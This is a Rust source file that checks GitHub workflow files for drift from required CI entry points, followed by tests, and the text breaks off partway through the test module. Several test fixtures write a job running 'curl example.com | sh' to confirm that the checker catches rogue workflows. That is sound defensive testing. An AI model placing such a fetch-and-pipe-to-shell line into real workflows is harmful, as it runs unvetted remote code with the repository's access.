                "{f}: job `{}` does not need `{}`, directly or through a job that does, so it \
                 can publish before the full browser matrix passes",
                job.id, gates[0]
            ));
        }
        if let Some(cond) = job
            .if_expr
            .as_deref()
            .filter(|e| RUNS_PAST_A_FAILURE.iter().any(|r| e.contains(r)))
        {
            out.push(format!(
                "{f}: job `{}` carries `if: {cond}`, which runs it whatever the full browser \
                 matrix ended as",
                job.id
            ));
        }
    }
    out
}

/// Every problem in `root`'s workflows.
///
/// The subject is the workflow DIRECTORY, never a constant listing three names: a file a constant
/// does not hold is one this check never reads, and GitHub runs it on the next push regardless. A
/// publishing workflow runs no checks, so it has no entry point to drift from.
fn scan(root: &Path) -> Result<Vec<String>> {
    let mut all = Vec::new();
    let mut parsed: Vec<(String, Workflow)> = Vec::new();
    let mut texts: Vec<(String, String)> = Vec::new();
    for path in action_pins::workflow_files(root)? {
        let file = path
            .strip_prefix(root)
            .unwrap_or(&path)
            .to_string_lossy()
            .replace('\\', "/");
        let file = file.as_str();
        let src = std::fs::read_to_string(&path)
            .with_context(|| format!("reading {}", path.display()))?;
        let wf = parse(&src).with_context(|| format!("parsing {file}"))?;
        // Labels before the skip: a publishing workflow runs on a runner image too.
        all.extend(runner_label_problems(
            file,
            &wf,
            !action_pins::publishes(file),
        ));
        if !action_pins::publishes(file) {
            all.extend(problems(file, &wf));
            let mut seen = std::collections::BTreeSet::new();
            for uses in wf
                .jobs
                .iter()
                .flat_map(|j| &j.steps)
                .filter_map(Step::local_action)
            {
                if seen.insert(uses) {
                    let dir = root.join(uses.trim_start_matches("./"));
                    let action = ["action.yml", "action.yaml"]
                        .iter()
                        .find_map(|n| std::fs::read_to_string(dir.join(n)).ok());
                    all.extend(local_action_problems(file, uses, action.as_deref()));
                }
            }
        }
        parsed.push((file.to_owned(), wf));
        texts.push((file.to_owned(), src));
    }
    let sources: Vec<(&str, &str)> = texts
        .iter()
        .map(|(f, s)| (f.as_str(), s.as_str()))
        .collect();
    all.extend(warm_prefix_problems(&sources));
    match parsed
        .iter()
        .find(|(f, _)| f == ci_job::SCHEDULED_FAILURE_WORKFLOW)
    {
        Some((_, watcher)) => all.extend(scheduled_watch_problems(&parsed, watcher)),
        None => all.push(format!(
            "{}: missing, so no scheduled failure notifies anyone",
            ci_job::SCHEDULED_FAILURE_WORKFLOW
        )),
    }
    all.extend(e2e_full_problems(
        std::fs::read_to_string(root.join(ci_job::E2E_FULL_WORKFLOW))
            .ok()
            .as_deref(),
    ));
    for j in JOBS {
        if !root.join(j.workflow).is_file() {
            all.push(format!(
                "ci-job {} names {}, which is not a file",
                j.name, j.workflow
            ));
        }
    }
    let read = |f: &str| std::fs::read_to_string(root.join(f)).unwrap_or_default();
    let restorers: Vec<(&str, String)> =
        WARM_CACHE_JOBS.iter().map(|(f, _)| (*f, read(f))).collect();
    let restorers: Vec<(&str, &str)> = restorers.iter().map(|(f, s)| (*f, s.as_str())).collect();
    all.extend(cache_warm_problems(
        &restorers,
        &read(ci_job::CACHE_WARM_WORKFLOW),
    ));
    all.extend(ci_job::e2e_parity_problems(root));
    all.extend(crate::gate_flakes::vitest_pin_problems(root));
    all.extend(security_cache_problems(&read(ci_job::SECURITY_WORKFLOW)));
    all.extend(release_problems(&read(ci_job::RELEASE_WORKFLOW)));
    Ok(all)
}

pub fn check(root: &Path) -> Result<()> {
    let all = scan(root)?;
    if all.is_empty() {
        println!("workflow drift: every workflow job calls its `cargo xtask ci-job` entry point");
        return Ok(());
    }
    eprintln!("\x1b[31mworkflow drift: {} problem(s):\x1b[0m", all.len());
    for p in &all {
        eprintln!("  {p}");
    }
    bail!("{} problem(s), listed above", all.len())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::ci_job::{
        CI_WORKFLOW, COVERAGE_WORKFLOW, DEPENDENCY_GUARD_WORKFLOW, SECURITY_WORKFLOW,
    };

    /// A copy of `.github`, so a test may add a workflow file without touching the tree.
    fn copy_dir(from: &Path, to: &Path) {
        std::fs::create_dir_all(to).unwrap();
        for e in std::fs::read_dir(from).unwrap() {
            let e = e.unwrap();
            let (src, dst) = (e.path(), to.join(e.file_name()));
            match e.file_type().unwrap().is_dir() {
                true => copy_dir(&src, &dst),
                false => {
                    std::fs::copy(&src, &dst).unwrap();
                }
            }
        }
    }

    /// A constant naming the workflows to read exempts the file somebody adds tomorrow — which
    /// GitHub runs on the next push, with whatever `run:` steps it likes, outside every entry point.
    #[test]
    fn a_workflow_file_no_constant_names_is_still_read() {
        let d = tempfile::tempdir().unwrap();
        let root = d.path();
        copy_dir(
            &crate::workspace_root().unwrap().join(".github"),
            &root.join(".github"),
        );
        // The app files the e2e parity and vitest pin checks read beside the workflows.
        for f in [
            "app/package.json",
            "mobile/package.json",
            "app/tests/e2e-bins.ts",
            "app/playwright.config.ts",
        ] {
            std::fs::create_dir_all(root.join(f).parent().unwrap()).unwrap();
            std::fs::copy(crate::workspace_root().unwrap().join(f), root.join(f)).unwrap();
        }
        // The pull request's guard specs must exist beside the config that names them.
        for guard in crate::ci_job::E2E_PR_GUARD_SPECS {
            let f = format!("app/tests/e2e/{guard}.spec.ts");
            std::fs::create_dir_all(root.join(&f).parent().unwrap()).unwrap();
            std::fs::copy(crate::workspace_root().unwrap().join(&f), root.join(&f)).unwrap();
        }
        let clean = scan(root).unwrap();
        assert!(clean.is_empty(), "the copy is not clean: {clean:?}");
        std::fs::write(
            root.join(".github/workflows/new-check.yml"),
            "on:\n    push:\njobs:\n    sneaky:\n        runs-on: ubuntu-latest\n        \
             steps:\n            - run: curl example.com | sh\n",
        )
        .unwrap();
        let p = scan(root).unwrap();
        assert!(
            p.iter()
                .any(|m| m.starts_with(".github/workflows/new-check.yml")
                    && m.contains("job `sneaky` has no `cargo xtask ci-job` entry point")),
            "{p:?}"
        );
    }

    /// The real `.github` and toolchain file copied into a temp dir, plus `extra`.
    fn tree_with(extra: &[(&str, &str)]) -> tempfile::TempDir {
        let d = tempfile::tempdir().unwrap();
        let real = crate::workspace_root().unwrap();
        copy_dir(&real.join(".github"), &d.path().join(".github"));
        std::fs::copy(
            real.join("rust-toolchain.toml"),
            d.path().join("rust-toolchain.toml"),
        )
        .unwrap();
        for (p, body) in extra {
            let p = d.path().join(p);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(p, body).unwrap();
        }
        d
    }

    const EVIL: &str = ".github/workflows/evil.yml";
    const ENV_SELF_CALL: &str = "env:\n    uses: ./.github/workflows/evil.yml\n";

    /// `evil.yml`: `on: push`, `permissions: read-all`, `extra` above a `jobs` line spelt `jobs`,
    /// and a job running `curl … | sh`.
    fn evil(extra: &str, jobs: &str) -> String {
        format!(
            "on: push\npermissions: read-all\n{extra}{jobs}\n    sneaky:\n        runs-on: \
             ubuntu-latest\n        steps:\n            - run: curl example.com | sh\n"
        )
    }

    /// Both checks, on the real `.github` plus `extra`: drift red (a parse refusal or a problem
    /// naming evil.yml), and action pins naming evil.yml as unaccounted.
    fn red_in_both(extra: &[(&str, &str)]) {
        let d = tree_with(extra);
        let drift = scan(d.path());
        assert!(
            match &drift {
                Err(e) => format!("{e:#}").contains("evil.yml"),
                Ok(p) => p.iter().any(|m| m.starts_with(EVIL)),
            },
            "drift passed: {drift:?}\n{extra:?}"
        );
        let pins = action_pins::scan(d.path(), "1.99.0").unwrap().1;
        assert!(
            pins.iter()
                .any(|m| m.starts_with(EVIL) && m.contains("no `ci-job` entry point")),
            "action pins passed: {pins:?}\n{extra:?}"
        );
    }

    #[test]
    fn review_row_plain_jobs_with_a_self_call() {
        red_in_both(&[(EVIL, &evil(ENV_SELF_CALL, "jobs:"))]);
    }

    #[test]
    fn review_row_quoted_jobs_without_a_call() {
        red_in_both(&[(EVIL, &evil("", "\"jobs\":"))]);
    }

    #[test]
    fn review_row_commented_jobs_without_a_call() {
        red_in_both(&[(EVIL, &evil("", "jobs: # comment"))]);
    }

    #[test]
    fn review_row_quoted_jobs_with_a_self_call() {
        red_in_both(&[(EVIL, &evil(ENV_SELF_CALL, "\"jobs\":"))]);
    }

    /// The review's whole scenario.
    #[test]
    fn review_row_commented_jobs_with_a_self_call() {
        red_in_both(&[(EVIL, &evil(ENV_SELF_CALL, "jobs: # the checks"))]);
    }

    #[test]
    fn review_row_spaced_jobs_with_a_self_call() {
        red_in_both(&[(EVIL, &evil(ENV_SELF_CALL, "jobs :"))]);
    }

    #[test]
    fn review_row_commented_jobs_with_an_unused_decoy_action() {
        red_in_both(&[
            (EVIL, &evil("", "jobs: # the checks")),
            (
                ".github/actions/decoy/action.yml",
                "runs:\n    using: composite\n    steps:\n        - uses: ./.github/workflows/evil.yml\n",
            ),
        ]);
    }

    /// A job-level call to itself is a real call shape, and still accounts for nothing.
    #[test]
    fn a_job_level_self_call_accounts_for_nothing() {
        let src = "on: push\npermissions: read-all\njobs:\n    me:\n        uses: \
                   ./.github/workflows/evil.yml\n    sneaky:\n        runs-on: ubuntu-latest\n        \
                   steps:\n            - run: curl example.com | sh\n";
        red_in_both(&[(EVIL, src)]);
    }

    #[test]
    fn an_anchored_jobs_key_is_refused() {
        red_in_both(&[(EVIL, &evil("", "jobs: &j"))]);
    }

    /// A ring of files calling each other has no accounted root, so neither is accounted.
    #[test]
    fn a_ring_of_calls_accounts_for_nothing() {
        let call = |to: &str| {
            format!(
                "on: push\npermissions: read-all\njobs:\n    c:\n        uses: ./.github/workflows/{to}\n"
            )
        };
        let d = tree_with(&[
            (EVIL, &call("ring.yml")),
            (".github/workflows/ring.yml", &call("evil.yml")),
        ]);
        let pins = action_pins::scan(d.path(), "1.99.0").unwrap().1;
        for f in [EVIL, ".github/workflows/ring.yml"] {
            assert!(
                pins.iter()
                    .any(|m| m.starts_with(f) && m.contains("no `ci-job` entry point")),
                "{f}: {pins:?}"
            );
        }
    }

    /// The accept side: a comment beside `jobs:` is read as `jobs:`, and every form the real
    /// workflows use still parses.
    #[test]
    fn a_comment_beside_the_jobs_key_is_still_the_jobs_key() {
        let wf = parse(&evil("", "jobs: # the checks")).unwrap();
        assert_eq!(wf.jobs.len(), 1);
        assert_eq!(wf.jobs[0].id, "sneaky");
        let wf = parse(&evil("", "jobs:\t# tab-separated")).unwrap();
        assert_eq!(wf.jobs.len(), 1);
        let wf = parse("on: # triggers\n    push:\njobs:\n    a:\n        runs-on: x\n").unwrap();
        assert_eq!(wf.on_block, ["push:"]);
        for f in [CI_WORKFLOW, COVERAGE_WORKFLOW, SECURITY_WORKFLOW] {
            assert!(!parse(&real(f)).unwrap().jobs.is_empty(), "{f}");
        }
    }

    #[test]
    fn a_top_level_key_this_parser_cannot_read_is_refused() {
        for (src, needle) in [
            ("\"jobs\":\n    a:\n", "write it as `jobs:`"),
            ("'jobs':\n    a:\n", "write it as `jobs:`"),
            ("jobs :\n    a:\n", "write it as `jobs:`"),
            ("Jobs:\n    a:\n", "write it as `jobs:`"),
            ("jobs: {}\n", "write it as `jobs:`"),
            ("\"on\":\n    push:\njobs:\n", "write it as `on:`"),
            (
                "jobs:\n    a:\n        runs-on: x\njobs:\n    b:\n        runs-on: x\n",
                "appears twice",
            ),
            ("just a scalar\n", "not a `key:` line"),
            ("jobs:#x\n", "not a `key:` line"),
            ("x: *a\n", "YAML alias"),
            ("<<: *base\njobs:\n", "merge key"),
        ] {
            let e = format!("{:#}", parse(src).unwrap_err());
            assert!(e.contains(needle), "{src}: {e}");
        }
    }

    fn real(file: &str) -> String {
        std::fs::read_to_string(crate::workspace_root().unwrap().join(file)).unwrap()
    }

    fn problems_of(file: &str, src: &str) -> Vec<String> {
        problems(file, &parse(src).unwrap())
    }

    fn mutated(file: &str, from: &str, to: &str) -> Vec<String> {
        let src = real(file);
        assert!(
            src.contains(from),
            "mutation anchor `{from}` absent from {file}"
        );
        problems_of(file, &src.replacen(from, to, 1))
    }

    fn playwright_control(file: &str, id: &str) -> Workflow {
        let wf = parse(&real(file)).unwrap();
        assert!(wf.jobs.iter().any(|j| j.id == id));
        let clean = problems(file, &wf);
        assert!(clean.is_empty(), "{file}: provisioned control: {clean:?}");
        wf
    }

    fn playwright_step(job: &Job, name: &str) -> usize {
        let matches: Vec<usize> = job
            .steps
            .iter()
            .enumerate()
            .filter_map(|(at, s)| (s.name.as_deref() == Some(name)).then_some(at))
            .collect();
        assert_eq!(matches.len(), 1, "{}: {name}", job.id);
        matches[0]
    }

    fn playwright_prerequisite_is_red(change: impl Fn(&mut Job)) {
        let mut missed = Vec::new();
        for (file, id) in [(CI_WORKFLOW, "test"), (COVERAGE_WORKFLOW, "coverage")] {
            let mut wf = playwright_control(file, id);
            change(wf.jobs.iter_mut().find(|j| j.id == id).unwrap());
            let p = problems(file, &wf);
            if !p.iter().any(|m| {
                m.contains(&format!("job `{id}`"))
                    && m.to_ascii_lowercase().contains("playwright")
                    && m.to_ascii_lowercase().contains("prerequisite")
                    && ["missing", "wrong", "conditional", "after"]
                        .iter()
                        .any(|reason| m.contains(reason))
                    && ["add ", "use ", "set ", "run exactly ", "remove ", "move "]
                        .iter()
                        .any(|action| m.contains(action))
            }) {
                missed.push(format!("{file}: {p:?}"));
            }
        }
        assert!(
            missed.is_empty(),
            "missing dedicated Playwright-prerequisite diagnostic: {missed:?}"
        );
    }

    #[test]
    fn playwright_prerequisite_missing_working_directory_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install app dependencies");
            job.steps[at].working_directory = None;
        });
    }

    #[test]
    fn playwright_prerequisite_missing_pnpm_pin_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install pnpm");
            job.steps[at].uses = Some("pnpm/action-setup".into());
        });
    }

    #[test]
    fn playwright_prerequisite_missing_pnpm_input_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install pnpm");
            job.steps[at].with.clear();
        });
    }

    #[test]
    fn playwright_prerequisite_missing_language_servers_is_red() {
        playwright_prerequisite_is_red(|job| {
            job.steps.remove(playwright_step(job, "Language servers"));
        });
    }

    #[test]
    fn playwright_prerequisite_conditional_language_servers_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Language servers");
            job.steps[at].if_expr = Some("${{ !env.ACT }}".into());
        });
    }

    #[test]
    fn playwright_prerequisite_pnpm_before_language_servers_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install pnpm");
            let setup = job.steps.remove(at);
            let before = playwright_step(job, "Language servers");
            job.steps.insert(before, setup);
        });
    }

    #[test]
    fn playwright_prerequisite_whole_yaml_controls_and_deletions() {
        for (file, id) in [(CI_WORKFLOW, "test"), (COVERAGE_WORKFLOW, "coverage")] {
            let src = real(file);
            assert!(problems_of(file, &src).is_empty(), "{file}");
            let wf = parse(&src).unwrap();
            let job = wf.jobs.iter().find(|j| j.id == id).unwrap();
            let install = &job.steps[playwright_step(job, "Install app dependencies")];
            assert_eq!(install.working_directory.as_deref(), Some("app"));
            let start = src.find(&format!("\n    {id}:\n")).unwrap();
            for name in [
                "Language servers",
                "Install pnpm",
                "Install app dependencies",
            ] {
                let at = start
                    + src[start..]
                        .find(&format!("            - name: {name}\n"))
                        .unwrap();
                let end = src[at + 1..]
                    .find("\n            - ")
                    .map_or(src.len(), |next| at + 1 + next + 1);
                let mut deleted = src.clone();
                deleted.replace_range(at..end, "");
                let p = problems_of(file, &deleted);
                assert!(
                    p.iter().any(|m| m.contains(&format!("job `{id}`"))
                        && m.contains("Playwright prerequisite")
                        && m.contains("missing")),
                    "{file}: {name}: {p:?}"
                );
            }
        }
    }

    #[test]
    fn playwright_prerequisite_is_semantic_not_step_names() {
        for (file, id) in [(CI_WORKFLOW, "test"), (COVERAGE_WORKFLOW, "coverage")] {
            let mut wf = playwright_control(file, id);
            let job = wf.jobs.iter_mut().find(|j| j.id == id).unwrap();
            for step in &mut job.steps {
                step.name = Some("Install renamed setup".into());
            }
            assert!(problems(file, &wf).is_empty());
        }
    }

    #[test]
    fn playwright_prerequisite_is_scoped_to_file_and_job() {
        for (file, id) in [(CI_WORKFLOW, "test"), (COVERAGE_WORKFLOW, "coverage")] {
            let mut wf = playwright_control(file, id);
            wf.jobs
                .iter_mut()
                .find(|j| j.id == id)
                .unwrap()
                .steps
                .clear();
            let other = if file == CI_WORKFLOW {
                COVERAGE_WORKFLOW
            } else {
                CI_WORKFLOW
            };
            assert!(
                !problems(other, &wf)
                    .iter()
                    .any(|m| m.contains("Playwright prerequisite"))
            );
        }
    }

    #[test]
    fn playwright_prerequisite_missing_pnpm_setup_is_red() {
        playwright_prerequisite_is_red(|job| {
            job.steps.remove(playwright_step(job, "Install pnpm"));
        });
    }

    #[test]
    fn playwright_prerequisite_missing_app_install_is_red() {
        playwright_prerequisite_is_red(|job| {
            job.steps
                .remove(playwright_step(job, "Install app dependencies"));
        });
    }

    #[test]
    fn playwright_prerequisite_nonfrozen_install_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install app dependencies");
            job.steps[at].run = Some("pnpm install".into());
        });
    }

    #[test]
    fn playwright_prerequisite_wrong_working_directory_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install app dependencies");
            assert_eq!(job.steps[at].working_directory.as_deref(), Some("app"));
            job.steps[at].working_directory = Some("mobile".into());
        });
    }

    #[test]
    fn playwright_prerequisite_conditional_setup_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install pnpm");
            job.steps[at].if_expr = Some("${{ !env.ACT }}".into());
        });
    }

    #[test]
    fn playwright_prerequisite_conditional_entry_is_red() {
        for (file, id) in [(CI_WORKFLOW, "test"), (COVERAGE_WORKFLOW, "coverage")] {
            let src = real(file);
            let entry = format!("              run: cargo xtask ci-job {id}\n");
            assert_eq!(src.matches(&entry).count(), 1);
            let conditional = src.replacen(
                &entry,
                &format!("              if: ${{{{ false }}}}\n{entry}"),
                1,
            );
            let p = problems_of(file, &conditional);
            assert!(
                p.iter().any(|m| {
                    m.contains(&format!("job `{id}`"))
                        && m.contains("Playwright prerequisite")
                        && m.contains("entry point")
                        && m.contains("conditional")
                }),
                "{file}: {p:?}"
            );
        }
    }

    #[test]
    fn playwright_prerequisite_conditional_install_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install app dependencies");
            job.steps[at].if_expr = Some("${{ !env.ACT }}".into());
        });
    }

    #[test]
    fn playwright_prerequisite_install_before_language_servers_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install app dependencies");
            let install = job.steps.remove(at);
            let before = playwright_step(job, "Language servers");
            job.steps.insert(before, install);
        });
    }

    #[test]
    fn playwright_prerequisite_install_before_pnpm_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install app dependencies");
            let install = job.steps.remove(at);
            let before = playwright_step(job, "Install pnpm");
            job.steps.insert(before, install);
        });
    }

    #[test]
    fn playwright_prerequisite_setup_after_entry_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install pnpm");
            let setup = job.steps.remove(at);
            let entry = playwright_step(job, "Checks");
            job.steps.insert(entry + 1, setup);
        });
    }

    #[test]
    fn playwright_prerequisite_install_after_entry_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install app dependencies");
            let install = job.steps.remove(at);
            let entry = playwright_step(job, "Checks");
            job.steps.insert(entry + 1, install);
        });
    }

    #[test]
    fn playwright_prerequisite_wrong_pnpm_pin_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install pnpm");
            job.steps[at].uses = Some("pnpm/action-setup@v6".into());
        });
    }

    #[test]
    fn playwright_prerequisite_wrong_pnpm_input_is_red() {
        playwright_prerequisite_is_red(|job| {
            let at = playwright_step(job, "Install pnpm");
            assert_eq!(
                job.steps[at].with,
                [(
                    "package_json_file".to_owned(),
                    "app/package.json".to_owned()
                )]
            );
            job.steps[at].with[0].1 = "mobile/package.json".into();
        });
    }

    fn playwright_continue_on_error_is_red(value: &str) {
        let mut missed = Vec::new();
        for (file, id) in [(CI_WORKFLOW, "test"), (COVERAGE_WORKFLOW, "coverage")] {
            let src = real(file);
            assert!(problems_of(file, &src).is_empty(), "{file}: control");
            let start = src.find(&format!("\n    {id}:\n")).unwrap();
            for name in [
                "Language servers",
                "Install pnpm",
                "Install app dependencies",
                "Checks",
            ] {
                let anchor = format!("            - name: {name}\n");
                let at = start + src[start..].find(&anchor).unwrap() + anchor.len();
                let with_value = |value: &str| {
                    let mut changed = src.clone();
                    changed.insert_str(at, &format!("              continue-on-error: {value}\n"));
                    problems_of(file, &changed)
                };
                let control = with_value("false");
                assert!(
                    control.is_empty(),
                    "{file}: {name}: false control: {control:?}"
                );
                let p = with_value(value);
                if !p.iter().any(|m| {
                    m.contains(&format!("job `{id}`"))
                        && m.contains("Playwright prerequisite")
                        && m.contains("continue-on-error")
                }) {
                    missed.push(format!("{file}: {name}: {value}: {p:?}"));
                }
            }
        }
        assert!(missed.is_empty(), "continue-on-error bypass: {missed:?}");
    }

    #[test]
    fn playwright_prerequisite_continue_on_error_true_is_red() {
        playwright_continue_on_error_is_red("true");
    }

    #[test]
    fn playwright_prerequisite_continue_on_error_expression_is_red() {
        playwright_continue_on_error_is_red("${{ !env.ACT }}");
    }

    #[test]
    fn the_real_workflows_conform() {
        check(&crate::workspace_root().unwrap()).unwrap();
    }

    #[test]
    fn a_job_running_its_check_outside_the_entry_point_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "run: cargo xtask ci-job test",
            "run: cargo nextest run --workspace",
        );
        assert!(p.iter().any(|m| m.contains("job `test` must run")), "{p:?}");
    }

    #[test]
    fn an_extra_check_step_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "            - name: Checks\n              run: cargo xtask ci-job lint",
            "            - name: clippy extra\n              run: cargo clippy\n\n            \
             - name: Checks\n              run: cargo xtask ci-job lint",
        );
        assert!(p.iter().any(|m| m.contains("step `clippy extra`")), "{p:?}");
    }

    #[test]
    fn a_setup_named_step_calling_xtask_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "            - name: Checks\n              run: cargo xtask ci-job lint",
            "            - name: Install sneaky\n              run: cargo xtask foundation\n\n            \
             - name: Checks\n              run: cargo xtask ci-job lint",
        );
        assert!(
            p.iter().any(|m| m.contains("step `Install sneaky`")),
            "{p:?}"
        );
    }

    #[test]
    fn a_renamed_job_is_red_both_ways() {
        let p = mutated(CI_WORKFLOW, "\n    lint:\n", "\n    lint2:\n");
        assert!(p.iter().any(|m| m.contains("job `lint2` has no")), "{p:?}");
        assert!(
            p.iter()
                .any(|m| m.contains("`ci-job lint` has no workflow job")),
            "{p:?}"
        );
    }

    #[test]
    fn a_filtered_job_that_fails_open_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "needs.changes.outputs.tauri_suites != 'false'",
            "needs.changes.outputs.tauri_suites == 'true'",
        );
        assert!(
            p.iter().any(|m| m.contains("`tauri-suites` must carry")),
            "{p:?}"
        );
    }

    #[test]
    fn a_filtered_job_without_the_selector_is_red() {
        let p = mutated(CI_WORKFLOW, "        needs: changes\n", "");
        assert!(
            p.iter().any(|m| m.contains("must `needs: changes`")),
            "{p:?}"
        );
    }

    #[test]
    fn a_missing_selector_output_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "tauri_suites: ${{ steps.select.outputs.tauri_suites }}",
            "other: ${{ steps.select.outputs.other }}",
        );
        assert!(
            p.iter().any(|m| m.contains("must declare the output")),
            "{p:?}"
        );
    }

    /// Every job the map may skip runs on the map's word: each one dropped from the selector's
    /// outputs is red.
    #[test]
    fn every_mapped_job_and_the_test_packages_are_selector_outputs() {
        for key in [
            "lint",
            "test",
            "tauri_suites",
            "frontend_static",
            "frontend_unit",
            "test_packages",
        ] {
            let line = format!("            {key}: ${{{{ steps.select.outputs.{key} }}}}\n");
            let p = mutated(CI_WORKFLOW, &line, "");
            assert!(
                p.iter()
                    .any(|m| m.contains("must declare the output") && m.contains(key)),
                "{key}: {p:?}"
            );
        }
    }

    #[test]
    fn a_test_job_that_drops_the_packages_env_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "                  XTASK_CI_TEST_PACKAGES: ${{ needs.changes.outputs.test_packages }}\n",
            "",
        );
        assert!(
            p.iter().any(|m| m.contains("job `test` must pass")),
            "{p:?}"
        );
    }

    /// A job the roll-up does not need is one whose failure merges; a roll-up that runs only on
    /// success hides every failure; a roll-up whose script passes anything blocks nothing.
    #[test]
    fn a_roll_up_that_can_miss_a_failure_is_red() {
        let p = mutated(CI_WORKFLOW, "            - tauri-suites\n", "");
        assert!(
            p.iter()
                .any(|m| m.contains("`ci-result` must `needs: tauri-suites`")),
            "{p:?}"
        );
        let p = mutated(CI_WORKFLOW, "if: ${{ always() }}", "if: ${{ success() }}");
        assert!(
            p.iter()
                .any(|m| m.contains("must carry `if: ${{ always() }}`")),
            "{p:?}"
        );
        let p = mutated(CI_WORKFLOW, "success|skipped)", "success|skipped|failure)");
        assert!(
            p.iter().any(|m| m.contains("exactly the roll-up script")),
            "{p:?}"
        );
        let p = mutated(
            CI_WORKFLOW,
            "                  RESULTS: ${{ join(needs.*.result, ' ') }}\n",
            "",
        );
        assert!(p.iter().any(|m| m.contains("must set `RESULTS")), "{p:?}");
        let p = mutated(CI_WORKFLOW, "\n    ci-result:\n", "\n    rollup:\n");
        assert!(
            p.iter().any(|m| m.contains("need the `ci-result` roll-up")),
            "{p:?}"
        );
    }

    /// `[from, …, to]` as a workflow writes a shard list.
    fn shard_list(from: u32, to: u32) -> String {
        let items: Vec<String> = (from..=to).map(|i| i.to_string()).collect();
        format!("[{}]", items.join(", "))
    }

    /// Every way a shard of job `id` in `file` can drop out of the verdict is red: a shard missing
    /// from the matrix or one too many, a matrix reshaped by another key or `include`, fail-fast
    /// cancelling the other shards, the env line wrong or gone, a stale name, no strategy at all.
    /// `file`'s problems with `from` replaced by `to` once, inside job `id`'s own lines: two
    /// sharded jobs in one workflow share lines a whole-file replace would hit in the wrong job.
    fn mutated_in_job(file: &str, id: &str, from: &str, to: &str) -> Vec<String> {
        let src = real(file);
        let head = format!("\n    {id}:\n");
        let start = src
            .find(&head)
            .unwrap_or_else(|| panic!("{file} has a `{id}` job"))
            + 1;
        let body = start + head.len() - 1;
        let end = src[body..]
            .match_indices('\n')
            .map(|(at, _)| body + at + 1)
            .find(|&at| {
                let rest = &src[at..];
                rest.starts_with("    ") && !rest[4..].starts_with([' ', '\n'])
            })
            .unwrap_or(src.len());
        let job = &src[start..end];
        assert!(
            job.contains(from),
            "mutation anchor `{from}` absent from {file}'s `{id}` job"
        );
        let src = format!(
            "{}{}{}",
            &src[..start],
            job.replacen(from, to, 1),
            &src[end..]
        );
        problems_of(file, &src)
    }

    fn every_way_a_shard_drops_out_is_red(file: &str, id: &str, n: u32, var: &str, name: &str) {
        let job = parse(&real(file))
            .unwrap()
            .jobs
            .into_iter()
            .find(|j| j.id == id)
            .unwrap_or_else(|| panic!("{file} has a `{id}` job"));
        assert_eq!(shard_problems(file, &job, n), Vec::<String>::new());
        let all = shard_list(1, n);
        let s = job.strategy.as_ref().expect("the job has a strategy");
        assert_eq!(
            s.matrix,
            [("shard".to_owned(), all.clone())],
            "the parser reads the matrix"
        );
        let line = format!("                shard: {all}\n");
        let env = format!("{var}: ${{{{ matrix.shard }}}}/{n}");
        let name = format!("name: {name} · shard ${{{{ matrix.shard }}}}/{n})");
        let stale_name = name.replace(&format!("/{n})"), &format!("/{})", n + 1));
        let fewer = if n > 1 {
            shard_list(1, n - 1)
        } else {
            "[2]".to_owned()
        };
        for (from, to, want) in [
            (
                line.clone(),
                format!("                shard: {fewer}\n"),
                "exactly `matrix",
            ),
            (
                line.clone(),
                format!("                shard: {}\n", shard_list(1, n + 1)),
                "exactly `matrix",
            ),
            (
                line.clone(),
                format!(
                    "{line}                include:\n                    - shard: {}\n",
                    n + 1
                ),
                "exactly `matrix",
            ),
            (
                line.clone(),
                format!("{line}                os: [a, b]\n"),
                "exactly `matrix",
            ),
            (
                "            fail-fast: false\n".to_owned(),
                "            fail-fast: true\n".to_owned(),
                "`fail-fast: false`",
            ),
            (
                "            fail-fast: false\n".to_owned(),
                String::new(),
                "`fail-fast: false`",
            ),
            (
                "            fail-fast: false\n".to_owned(),
                "            fail-fast: false\n            max-parallel: 1\n".to_owned(),
                "must not set [\"max-parallel\"]",
            ),
            (
                env.clone(),
                format!("{var}: ${{{{ matrix.shard }}}}/{}", n + 1),
                &format!("must pass `{var}"),
            ),
            (
                format!("              env:\n                  {env}\n"),
                String::new(),
                &format!("must pass `{var}"),
            ),
            (name.clone(), stale_name, "must be named"),
            (
                format!(
                    "        strategy:\n            fail-fast: false\n            matrix:\n{line}"
                ),
                String::new(),
                "must shard by a `strategy:`",
            ),
        ] {
            let p = mutated_in_job(file, id, &from, &to);
            assert!(
                p.iter()
                    .any(|m| m.contains(&format!("job `{id}`")) && m.contains(want)),
                "{file}: {from:?} -> {to:?}: {p:?}"
            );
        }
    }

    /// A pull request's e2e run is one shard (`E2E_SHARDS`), still held to the shard rule so a
    /// second shard is a deliberate change of the constant; the roll-up needs it.
    #[test]
    fn every_e2e_shard_counts_toward_the_roll_up() {
        assert_eq!(ci_job::E2E_SHARDS, 1);
        every_way_a_shard_drops_out_is_red(
            CI_WORKFLOW,
            ci_job::E2E,
            ci_job::E2E_SHARDS,
            "XTASK_CI_E2E_SHARD",
            "e2e (Playwright",
        );
        let p = mutated(CI_WORKFLOW, "            - e2e\n", "");
        assert!(
            p.iter()
                .any(|m| m.contains("`ci-result` must `needs: e2e`")),
            "{p:?}"
        );
    }

    /// The whole matrix runs in `E2E_FULL_SHARDS` shards, held to the same rule.
    #[test]
